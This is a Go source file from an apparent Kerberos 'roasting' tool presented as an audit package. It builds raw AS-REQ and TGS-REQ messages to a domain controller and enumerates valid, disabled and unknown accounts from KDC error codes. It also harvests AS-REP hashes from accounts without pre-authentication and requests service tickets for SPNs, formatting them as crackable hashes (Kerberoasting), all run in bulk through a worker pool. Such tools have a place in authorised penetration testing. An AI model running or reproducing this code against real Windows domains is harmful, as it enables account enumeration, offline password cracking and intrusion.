package audit

import (
	"fmt"
	"time"

	"github.com/fecailabs/roastly/internal/crypto"
	"github.com/fecailabs/roastly/internal/kdc"
	"github.com/fecailabs/roastly/internal/output"
	"github.com/fecailabs/roastly/internal/parse"
	"github.com/fecailabs/roastly/internal/pool"
	"github.com/fecailabs/roastly/internal/request"
	"github.com/fecailabs/roastly/internal/roast"
)

type Options struct {
	Mode      string
	Realm     string
	DC        string
	Etype     string
	User      string
	Password  string
	Workers   int
	Timeout   time.Duration
	Delay     time.Duration
	Safe      int
	KeepGoing bool
}

type Auditor struct {
	opts Options
	host string
	port int
}

func New(opts Options) (*Auditor, error) {
	host, port, err := kdc.SplitHostPort(opts.DC)
	if err != nil {
		return nil, err
	}
	return &Auditor{opts: opts, host: host, port: port}, nil
}

func (a *Auditor) exchange(msg []byte) ([]byte, error) {
	return kdc.Options{Host: a.host, Port: a.port, Timeout: a.opts.Timeout}.Exchange(msg)
}

func (a *Auditor) runItems(items []string, fn func(string) roast.Result, out *output.Writer) output.Summary {
	stats := pool.Run(items, pool.Options{
		Workers:     a.opts.Workers,
		Delay:       a.opts.Delay,
		Safe:        a.opts.Safe,
		StopOnError: !a.opts.KeepGoing,
	}, fn, out.Result)
	if stats.StopReason != "" {
		out.Message("%s after %d attempt(s)", stats.StopReason, stats.Attempted)
	}
	return output.Summary{
		Mode:      a.opts.Mode,
		Attempted: stats.Attempted,
		Found:     stats.Found,
		Valid:     stats.Valid,
		Unknown:   stats.Unknown,
		Errors:    stats.Errors,
	}
}

func (a *Auditor) ScanUsers(users []string, out *output.Writer) output.Summary {
	out.Message("mode %s targeting %s via %s:%d (%d user(s), %d worker(s))",
		a.opts.Mode, a.opts.Realm, a.host, a.port, len(users), a.opts.Workers)
	return a.runItems(users, a.checkUser, out)
}

func (a *Auditor) ServiceTickets(user, password string, spns []string, out *output.Writer) output.Summary {
	res, tgt, ok := a.authenticate(user, password)
	if !ok {
		out.Result(res)
		return output.Summary{Mode: a.opts.Mode, Attempted: 1, Errors: 1}
	}
	out.Message("authenticated %s@%s, requesting %d service ticket(s)", user, tgt.Realm, len(spns))
	return a.runItems(spns, func(spn string) roast.Result {
		return a.requestTGS(tgt, spn)
	}, out)
}

func (a *Auditor) asRequestEtypes() []int {
	if a.opts.Etype == "aes256" {
		return []int{request.EtypeAES256, request.EtypeAES128}
	}
	return []int{request.EtypeRC4}
}

func (a *Auditor) tgsEtype() int {
	if a.opts.Etype == "aes256" {
		return request.EtypeAES256
	}
	return request.EtypeRC4
}

func nonce() uint32 {
	return uint32(time.Now().UnixNano() ^ (time.Now().UnixNano() >> 33))
}

func (a *Auditor) sendASReqNoPreAuth(user string) (*parse.Reply, error) {
	now := time.Now().UTC()
	msg := request.ASReqNoPreAuth(user, a.opts.Realm, a.asRequestEtypes(), nonce(), now)
	data, err := a.exchange(msg)
	if err != nil {
		return nil, err
	}
	return parse.Parse(data)
}

func (a *Auditor) authenticate(user, password string) (roast.Result, request.TGT, bool) {
	res := roast.Result{Mode: a.opts.Mode, User: user, Realm: a.opts.Realm}
	now := time.Now().UTC()
	key := crypto.NTHash(password)
	msg, err := request.ASReqPreAuth(user, a.opts.Realm, key, []int{request.EtypeRC4}, nonce(), now, nil)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res, request.TGT{}, false
	}
	data, err := a.exchange(msg)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res, request.TGT{}, false
	}
	rep, err := parse.Parse(data)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res, request.TGT{}, false
	}
	if rep.Kind == parse.KindError {
		if rep.ErrorCode == parse.ErrCodePreauthFailed {
			res.Status = roast.StatusBadPassword
		} else {
			res.Status = roast.StatusError
		}
		res.Detail = parse.ErrorCodeLabel(rep.ErrorCode)
		return res, request.TGT{}, false
	}
	plain, err := crypto.RC4HMACDecrypt(crypto.UsageASRepClientKey, key, rep.Cipher)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = "cannot decrypt AS-REP with rc4-hmac (account may enforce AES)"
		return res, request.TGT{}, false
	}
	_, sessionKey, err := parse.SessionKeyFromPlain(plain)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res, request.TGT{}, false
	}
	tgt := request.TGT{Realm: a.pickRealm(rep), Raw: rep.TicketRaw, SessionKey: sessionKey, SessionEtype: 23}
	return res, tgt, true
}

func (a *Auditor) checkUser(user string) roast.Result {
	res := roast.Result{Mode: a.opts.Mode, User: user, Realm: a.opts.Realm}
	rep, err := a.sendASReqNoPreAuth(user)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res
	}
	switch rep.Kind {
	case parse.KindError:
		res.Detail = parse.ErrorCodeLabel(rep.ErrorCode)
		switch rep.ErrorCode {
		case parse.ErrCodePreauthRequired, parse.ErrCodePreauthFailed:
			res.Status = roast.StatusValid
		case parse.ErrCodeCPrincipalUnknown:
			res.Status = roast.StatusUnknown
		case parse.ErrCodeClientRevoked:
			res.Status = roast.StatusDisabled
		default:
			res.Status = roast.StatusUnknown
		}
		return res
	case parse.KindASRep:
		res.Status = roast.StatusRoastable
		res.Detail = "DONT_REQ_PREAUTH"
		res.Etype = rep.Etype
		if a.opts.Mode != "asrep" {
			return res
		}
		hash, err := roast.FormatASRepHash(a.pickUser(rep, user), a.pickRealm(rep), rep.Etype, rep.Cipher)
		if err != nil {
			res.Status = roast.StatusError
			res.Detail = err.Error()
			return res
		}
		res.Hash = hash
		return res
	}
	res.Status = roast.StatusError
	res.Detail = "unexpected reply type"
	return res
}

func (a *Auditor) requestTGS(tgt request.TGT, spn string) roast.Result {
	res := roast.Result{Mode: a.opts.Mode, User: a.opts.User, Realm: tgt.Realm, SPN: spn}
	now := time.Now().UTC()
	msg, err := request.TGSReq(tgt.Realm, a.opts.User, spn, tgt, []int{a.tgsEtype()}, nonce(), now, nil)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res
	}
	data, err := a.exchange(msg)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res
	}
	rep, err := parse.Parse(data)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res
	}
	if rep.Kind == parse.KindError {
		res.Detail = parse.ErrorCodeLabel(rep.ErrorCode)
		if rep.ErrorCode == parse.ErrCodeSPrincipalUnknown {
			res.Status = roast.StatusSPNUnknown
		} else {
			res.Status = roast.StatusUnknown
		}
		return res
	}
	hash, err := roast.FormatTGSRepHash(a.pickUser(rep, a.opts.User), a.pickRealm(rep), rep.SPN(), rep.Etype, rep.Cipher)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res
	}
	res.Status = roast.StatusRoastable
	res.Etype = rep.Etype
	res.Hash = hash
	return res
}

func (a *Auditor) pickUser(rep *parse.Reply, fallback string) string {
	if rep.Cname != "" {
		return rep.Cname
	}
	return fallback
}

func (a *Auditor) pickRealm(rep *parse.Reply) string {
	if rep.Crealm != "" {
		return rep.Crealm
	}
	return fmt.Sprintf("%s", a.opts.Realm)
}
